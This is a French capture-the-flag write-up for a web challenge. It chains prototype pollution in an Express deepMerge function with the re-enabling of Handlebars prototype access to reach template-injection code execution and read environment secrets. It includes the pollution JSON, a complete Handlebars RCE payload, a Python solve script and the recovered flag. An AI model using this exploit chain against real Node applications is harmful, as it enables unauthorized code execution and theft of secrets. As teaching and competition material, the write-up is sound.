# Elden Lord: The Protectors of the Erdtree — Web (id 115, dynamic)

> *Two guardians bar the Erdtree: the Omen King, who takes any tribute without question, and the Elden Lord, who speaks only the rites he knows. Poison the one, and the other will speak a rite that was never his. The name is sundered in two halves. Make it whole.*

**Auteur :** al coach  
**Service :** https://web-elden-lord.challenges.bsides.shellmates.club  
**Fichier :** `dist.zip` (serveur Express complet)

L'application fournie est un serveur Node/Express (`server.js`) avec deux routeurs. Le premier, **Morgott** (`/morgott`), expose `POST /morgott/configure`, qui accepte un objet JSON « tribute » et le fusionne récursivement dans `throneConfig` via `deepMerge()`. Son `GET /morgott/sanctum` vérifie `gate.clearance >= 5` et renvoie alors la première moitié du flag (`MORGOTT_FLAG`). Le second, **Radagon** (`/radagon`), expose `POST /radagon/pray`, qui accepte un template **Handlebars** (`Handlebars.compile(prayer)`), le rend avec un contexte fixe `{name:'Tarnished', era:..., lord:'Radagon'}` et renvoie le résultat. Handlebars 4.7.8 bloque par défaut l'accès aux propriétés et méthodes héritées (`__proto__`, `constructor`, ...), mais cette protection est configurable via les options passées au runtime.

Le but est de « **poisonner** » Morgott pour obtenir la première moitié, puis d'utiliser cette pollution de prototype pour que Radagon « parle un rite qui n'était pas le sien » : exécuter du code Handlebars et lire la variable d'environnement `RADAGON_FLAG` (seconde moitié). Le flag final est `shellmates{firstHalf_secondHalf}`, comme le serveur l'indique lui-même : « speak thyself whole as `shellmates{first_second}` ».

## `deepMerge` laisse passer `__proto__`

La fonction de fusion utilisée par Morgott est celle-ci :

```js
function deepMerge(target, source) {
  for (const key in source) {
    if (source[key] && typeof source[key] === 'object' && !Array.isArray(source[key])) {
      if (!target[key] || typeof target[key] !== 'object') target[key] = {};
      deepMerge(target[key], source[key]);
    } else {
      target[key] = source[key];
    }
  }
  return target;
}
```

Rien ne filtre `__proto__` ni `constructor.prototype`. Avec `express.json`, `JSON.parse('{"__proto__": {...}}')` crée une propriété propre `__proto__` (JSON.parse ne déclenche pas le setter), et la boucle `for...in` de `deepMerge` descend dedans. Concrètement, `target` est `throneConfig`, un objet ordinaire ; `target["__proto__"]` renvoie `Object.prototype` ; puis `deepMerge(Object.prototype, source["__proto__"])` écrit donc directement des propriétés énumérables sur `Object.prototype`.

De l'autre côté, `GET /morgott/sanctum` fait :

```js
const gate = {};
if (gate.clearance >= 5) { ... firstHalf: process.env.MORGOTT_FLAG ... }
```

`gate` est un objet vide, mais il hérite d'`Object.prototype`. Si l'on a pollué `Object.prototype.clearance = 5`, la condition devient vraie et Morgott livre la première moitié sans autre vérification.

## Comment Handlebars se laisse réactiver

Le runtime Handlebars contient `internal/proto-access.js` :

```js
function createProtoAccessControl(runtimeOptions) {
  ...
  return {
    properties: {
      whitelist: createNewLookupObject(defaultPropertyWhiteList, runtimeOptions.allowedProtoProperties),
      defaultValue: runtimeOptions.allowProtoPropertiesByDefault
    },
    methods: {
      whitelist: createNewLookupObject(defaultMethodWhiteList, runtimeOptions.allowedProtoMethods),
      defaultValue: runtimeOptions.allowProtoMethodsByDefault
    }
  };
}
```

Quand `template(context)` est appelé sans second argument, `options` vaut `{}` et hérite d'`Object.prototype`. Si l'on a pollué `Object.prototype` avec :

```js
allowProtoPropertiesByDefault: true,
allowProtoMethodsByDefault: true,
allowedProtoMethods: { constructor: true, ... },
allowedProtoProperties: { __proto__: true }
```

alors `runtimeOptions.allowProtoPropertiesByDefault` et `allowProtoMethodsByDefault` valent `true`, et `allowedProtoMethods.constructor` ré-autorise explicitement `constructor` (qui est refusé par défaut dans `defaultMethodWhiteList`). La protection « anti-accès aux prototypes » tombe, ce qui rouvre le gadget Handlebars classique.

## Le JSON de pollution

Voici le corps envoyé :

```json
{
  "__proto__": {
    "clearance": 5,
    "allowProtoPropertiesByDefault": true,
    "allowProtoMethodsByDefault": true,
    "allowedProtoMethods": {
      "constructor": true,
      "__defineGetter__": true,
      "__defineSetter__": true,
      "__lookupGetter__": true
    },
    "allowedProtoProperties": { "__proto__": true }
  }
}
```

Détail amusant : `deepMerge` va ensuite parcourir les propriétés héritées de l'objet `source` (car `Object.prototype` vient d'être pollué) et, pour les propriétés objet (`allowedProtoMethods`, etc.), se retrouver à fusionner un objet avec lui-même via sa propriété héritée, provoquant une `RangeError: Maximum call stack size exceeded` et une réponse **500**. Peu importe : la pollution d'`Object.prototype` a déjà eu lieu dans le processus Express avant l'erreur, et elle persiste pour les requêtes suivantes tant que l'instance reste en vie.

## L'Omen Gate en conditions réelles

Sur le déploiement live, l'application Protectors n'est pas servie directement à la racine : chaque joueur obtient sa propre instance derrière un préfixe secret géré par le proxy `EldenPortalProxy`. Le code du proxy se trouve dans `/srv/proxy_source.zip` du pod Messmer (lisible grâce au SSTI de Messmer) et montre que :

- `POST /omen-gate/raise` est transmis à la première dimension (Forge), qui crée une instance par joueur et renvoie un JSON de la forme :

```json
{"speaker":"The Omen Gate",
 "message":"The gate groans open. A warded hall has been raised for thee alone — step through before it crumbles.",
 "path":"/omen-gate-2cb9128789f135884791b219/","ready":true,"expiresIn":1800}
```

- les requêtes `/omen-gate-<ward>/...` sont résolues par le proxy via `GET /api/omen-gate/resolve?ward=<ward>` puis reverse-proxyées vers le pod du joueur, après suppression du préfixe : `/omen-gate-<ward>/morgott/configure` arrive ainsi sur le pod sous `/morgott/configure`.

On peut donc appeler directement :

```text
POST https://web-elden-lord.challenges.bsides.shellmates.club/omen-gate/raise
GET  https://.../omen-gate-<ward>/morgott
POST https://.../omen-gate-<ward>/morgott/configure
...
```

## La première moitié avec Morgott

On envoie le JSON de pollution sur `POST <gate>/morgott/configure` ; une réponse 500 est attendue. Puis :

```bash
curl -s https://.../omen-gate-<ward>/morgott/sanctum
```

Réponse réelle :

```json
{
  "speaker": "Morgott, the Omen King",
  "message": "The wards part. Thou hast the clearance of the Golden Order itself. Hear, then, the truth the Order sundered in two and buried: a name, split between its Protectors. The Omen King keeps the FIRST half of it. The second is held by Radagon upon the Elden Throne within — take it from him, join the halves, and speak thyself whole as shellmates{first_second}.",
  "firstHalf": "y0u_4r3_th3",
  "note": "This is one half of a single flag. Seek the other half from Radagon."
}
```

Première moitié : `y0u_4r3_th3`.

## Faire parler Radagon

Avec la pollution toujours active, on envoie sur `POST <gate>/radagon/pray` le payload Handlebars classique :

```handlebars
{{#with "s" as |string|}}
  {{#with "e"}}
    {{#with split as |conslist|}}
      {{this.pop}}
      {{this.push (lookup string.sub "constructor")}}
      {{this.pop}}
      {{#with string.split as |codelist|}}
        {{this.pop}}
        {{this.push "return process.env.RADAGON_FLAG"}}
        {{this.pop}}
        {{#each conslist}}
          {{#with (string.sub.apply 0 codelist)}}
            {{this}}
          {{/with}}
        {{/each}}
      {{/with}}
    {{/with}}
  {{/with}}
{{/with}}
```

Le mécanisme est le suivant : dans `{{#with "s" as |string|}}`, `string` est la chaîne `"s"` et `string.sub` récupère `String.prototype.sub` (une fonction) grâce à l'accès aux méthodes héritées réactivé ; `(lookup string.sub "constructor")` récupère `Function`, le constructeur de `string.sub` ; `string.split` et `string.sub` désignent des fonctions de `String.prototype`, tandis que `conslist` sert de tableau de travail. On pousse dans `conslist` le constructeur `Function` puis le code `"return process.env.RADAGON_FLAG"`, et on applique `string.sub.apply 0 codelist` pour appeler `Function("return process.env.RADAGON_FLAG")`. L'exécution renvoie la valeur de `RADAGON_FLAG`, que `{{this}}` affiche.

Réponse réelle (le bruit correspond aux valeurs intermédiaires du template) :

```json
{
  "speaker": "Radagon",
  "response": "      e\n      2\n      [object Object]\n        function Function() { [native code] }\n        2\n        [object Object]\n            3ld3n_l0rd_54c21bdf2075\n"
}
```

Seconde moitié : `3ld3n_l0rd_54c21bdf2075`.

## Assembler le nom entier

Le message de Morgott donne explicitement le format : `shellmates{first_second}`, c'est-à-dire `shellmates{` + `firstHalf` + `_` + `secondHalf` + `}` :

```text
firstHalf  = y0u_4r3_th3
secondHalf = 3ld3n_l0rd_54c21bdf2075
flag       = shellmates{y0u_4r3_th3_3ld3n_l0rd_54c21bdf2075}
```

On retrouve bien la phrase en leetspeak : *you are the elden lord*.

## Le script complet

Le script `challenges/web/elden-lord-the-protectors-of-the-erdtree/solve.py` automatise tout le parcours : création de compte, `POST /omen-gate/raise`, pollution, sanctum, pray, assemblage. Testé sur une instance neuve, il affiche :

```text
[*] /omen-gate/raise : 200 True /omen-gate-8cc47820fb57527c921f32ff/
[*] /morgott/configure (pollution) : 500 (RangeError attendu, la pollution persiste)
[*] /morgott/sanctum : ... "firstHalf":"y0u_4r3_th3" ...
[+] firstHalf  = y0u_4r3_th3
[+] secondHalf = 3ld3n_l0rd_54c21bdf2075
[+] FLAG : shellmates{y0u_4r3_th3_3ld3n_l0rd_54c21bdf2075}
```

```python
#!/usr/bin/env python3
"""Elden Lord: The Protectors of the Erdtree (web, id 115).

Le déploiement live expose l'app Express par joueur derrière l'« Omen Gate » du
proxy : POST /omen-gate/raise crée une instance et renvoie /omen-gate-<ward>/.
Le proxy résout <ward> via /api/omen-gate/resolve puis reverse-proxy le reste
vers le pod Protectors (routes /morgott, /radagon, etc.).

Exploit :
  1. POST /morgott/configure avec un corps JSON contenant __proto__ pour
     polluer Object.prototype via deepMerge() :
       - clearance = 5  -> /morgott/sanctum croit que gate.clearance >= 5 et
         renvoie la première moitié du flag ;
       - allowProtoPropertiesByDefault / allowProtoMethodsByDefault = true,
         allowedProtoMethods.constructor = true ->
         Handlebars 4.7.8 laisse passer l'accès aux propriétés/méthodes héritées.
     (deepMerge récurse ensuite sur Object.prototype.pollué et renvoie 500
      RangeError, mais la pollution est déjà en place dans le processus.)
  2. GET /morgott/sanctum -> firstHalf.
  3. POST /radagon/pray avec le payload Handlebars bien connu qui construit
     Function via string.sub.constructor, exécute
     `return process.env.RADAGON_FLAG`, et l'affiche -> secondHalf.
  4. Flag final = shellmates{firstHalf_secondHalf}, conformément au message du
     serveur : "speak thyself whole as shellmates{first_second}".
"""
import json
import os
import re
import secrets
import time
import urllib3
import requests

urllib3.disable_warnings()
BASE = os.environ.get("BASE", "https://web-elden-lord.challenges.bsides.shellmates.club")
HERE = os.path.dirname(os.path.abspath(__file__))


def main():
    s = requests.Session()
    s.verify = False
    s.headers["Connection"] = "close"

    u = "herald" + secrets.token_hex(4)
    r = s.post(BASE + "/register", data={"username": u, "email": u + "@x.com", "password": "Password123"}, timeout=20)
    print("[*] Compte créé :", u, r.status_code, r.text[:80])

    # --- 1. Omen Gate : instance Protectors par joueur ---
    gate_path = None
    for _ in range(20):
        r = s.post(BASE + "/omen-gate/raise", json={}, timeout=20)
        j = r.json()
        gate_path = j.get("path")
        print("[*] omen-gate/raise :", r.status_code, j.get("ready"), gate_path)
        if j.get("ready"):
            break
        time.sleep(1.5)
    if not gate_path:
        raise SystemExit("[-] Omen Gate indisponible")
    G = BASE + gate_path.rstrip("/")

    # --- 2. Prototype pollution via deepMerge ---
    pollute = {
        "__proto__": {
            "clearance": 5,
            "allowProtoPropertiesByDefault": True,
            "allowProtoMethodsByDefault": True,
            "allowedProtoMethods": {
                "constructor": True,
                "__defineGetter__": True,
                "__defineSetter__": True,
                "__lookupGetter__": True,
            },
            "allowedProtoProperties": {"__proto__": True},
        }
    }
    r = s.post(G + "/morgott/configure", json=pollute, timeout=20)
    print("[*] /morgott/configure (pollution) :", r.status_code, "(500 RangeError attendu, la pollution persiste)")

    r = s.get(G + "/morgott/sanctum", timeout=20)
    print("[*] /morgott/sanctum :", r.status_code, r.text)
    first = r.json().get("firstHalf")
    if not first or first == "MORGOTT_FLAG_NOT_SET":
        raise SystemExit("[-] Première moitié non récupérée")

    # --- 3. Handlebars RCE via pollution pour lire process.env.RADAGON_FLAG ---
    prayer = '''{{#with "s" as |string|}}
  {{#with "e"}}
    {{#with split as |conslist|}}
      {{this.pop}}
      {{this.push (lookup string.sub "constructor")}}
      {{this.pop}}
      {{#with string.split as |codelist|}}
        {{this.pop}}
        {{this.push "return process.env.RADAGON_FLAG"}}
        {{this.pop}}
        {{#each conslist}}
          {{#with (string.sub.apply 0 codelist)}}
            {{this}}
          {{/with}}
        {{/each}}
      {{/with}}
    {{/with}}
  {{/with}}
{{/with}}'''
    r = s.post(G + "/radagon/pray", json={"prayer": prayer}, timeout=20)
    print("[*] /radagon/pray :", r.status_code, r.text[:600])
    resp = r.json().get("response", "")
    # La dernière ligne non vide contient la valeur de RADAGON_FLAG
    second = None
    for line in reversed(resp.splitlines()):
        tok = line.strip()
        if tok:
            second = tok
            break
    if not second:
        m = re.findall(r"[A-Za-z0-9_]{6,}", resp)
        second = m[-1] if m else None
    if not second:
        raise SystemExit("[-] Seconde moitié non récupérée")

    flag = f"shellmates{{{first}_{second}}}"
    print(f"[+] firstHalf  = {first}")
    print(f"[+] secondHalf = {second}")
    print("[+] FLAG :", flag)
    open(os.path.join(HERE, "protectors_flag.txt"), "w").write(flag + "\n")
    return flag


if __name__ == "__main__":
    main()
```

## Le flag

```text
shellmates{y0u_4r3_th3_3ld3n_l0rd_54c21bdf2075}
```
